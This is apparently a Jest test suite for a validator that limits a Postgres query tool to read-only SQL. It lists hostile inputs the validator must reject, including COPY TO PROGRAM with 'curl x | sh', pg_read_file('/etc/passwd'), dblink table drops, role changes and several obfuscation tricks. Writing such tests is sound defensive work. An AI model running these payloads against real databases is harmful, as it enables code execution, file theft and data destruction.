import { readOnlyStatementProblem } from './readOnlyStatement';

describe('as consultas do postgres_query', () => {
  it.each([
    'SELECT * FROM utilizadores',
    'with x as (select 1) select * from x',
    'EXPLAIN SELECT 1',
    'SHOW server_version',
    "SELECT 'pg_terminate_backend(1)' AS texto",
    'select count(*) from t; ',
  ])('aceita %s', (sql) => {
    expect(readOnlyStatementProblem(sql)).toBeNull();
  });

  it.each([
    "COPY (SELECT 1) TO PROGRAM 'curl x | sh'",
    "SELECT 1; COPY t TO PROGRAM 'sh'",
    'SELECT pg_terminate_backend(123)',
    "select dblink_exec('dbname=x', 'drop table t')",
    "SELECT pg_read_file('/etc/passwd')",
    'EXPLAIN ANALYZE DELETE FROM t',
    'DELETE FROM t',
    'select lo_export(1, $$/tmp/x$$)',
    `SELECT "pg_read_file"('/etc/passwd')`,
    `SELECT pg_catalog."pg_sleep"(600)`,
    `SELECT "pg_terminate_backend"(123)`,
    `SELECT "set_config"('role', 'postgres', true)`,
    "SELECT query_to_xml('select pg_read_file(''/etc/passwd'')', true, true, '')",
    `SELECT U&"\\0070g_read_file"('/etc/passwd')`,
    'EXPLAIN ANALYSE DELETE FROM t',
    'EXPLAIN (ANALYSE) DELETE FROM t',
    "SELECT E'\\'', pg_read_file('/etc/passwd') --'",
    'SELECT pg_read_file/* x */(1)',
    'SELECT 1 /* por fechar',
  ])('recusa %s', (sql) => {
    expect(readOnlyStatementProblem(sql)).not.toBeNull();
  });
});
